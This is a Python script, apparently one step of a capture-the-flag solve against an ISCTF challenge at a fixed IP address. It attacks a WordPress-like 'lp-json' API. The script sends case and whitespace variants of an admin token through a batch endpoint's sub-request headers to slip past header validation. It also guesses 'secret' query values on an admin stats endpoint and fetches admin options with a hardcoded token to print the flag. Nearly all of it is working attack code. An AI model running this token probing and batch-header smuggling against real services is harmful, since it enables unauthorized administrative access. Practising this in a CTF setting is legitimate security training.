# -*- coding: utf-8 -*-
"""t100: 补完 t99 中断的部分（带空白的值走 batch 子请求头，HTTP 库不允许直接发）
   + admin/stats 的 secret + flag 响应原文
"""
import json
import requests

BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
S = requests.Session()
ADM = "/lp-json/lp/v2/admin/options"
STA = "/lp-json/lp/v2/admin/stats"

def batch(path, headers):
    r = S.post(BASE + "/lp-json/lp/v2/batch",
               json={"requests": [{"path": path, "headers": headers}]},
               headers=UA, timeout=20)
    return r.json()["responses"][0]

print("=== 3. 头值比对规则（含空白，走 batch）===")
for v in ["adm_7f59bf", "ADM_7F59BF", " adm_7f59bf", "adm_7f59bf ", "  adm_7f59bf  ",
          "\tadm_7f59bf", "adm_7f59bf\t", "AdM_7f59Bf", "adm_7f59bf\r\n"]:
    try:
        resp = batch(ADM, {"X-LP-Token": v})
        print("  %-20r -> %s %s" % (v, resp["status"],
              "FLAG" if "ISCTF{" in json.dumps(resp["body"]) else ""))
    except Exception as e:
        print("  %-20r -> EXC %s" % (v, e))

print("\n=== 4. admin/stats + X-LP-Token + secret ===")
for q in ["", "?secret=1", "?secret=adm_7f59bf", "?secret=litepress",
          "?secret=ISCTF", "?secret=true"]:
    r = S.get(BASE + STA + q, headers={**UA, "X-LP-Token": "adm_7f59bf"}, timeout=20)
    print("  stats%-24s -> %d %s" % (q or "(none)", r.status_code, r.text[:100]))

print("\n=== 5. 最终 flag 响应原文 ===")
r = S.get(BASE + ADM, headers={**UA, "X-LP-Token": "adm_7f59bf"}, timeout=20)
print("  GET %s" % ADM)
print("  X-LP-Token: adm_7f59bf")
print("  => HTTP %d  %s" % (r.status_code, r.headers.get("Content-Type")))
print("  => %s" % r.text)
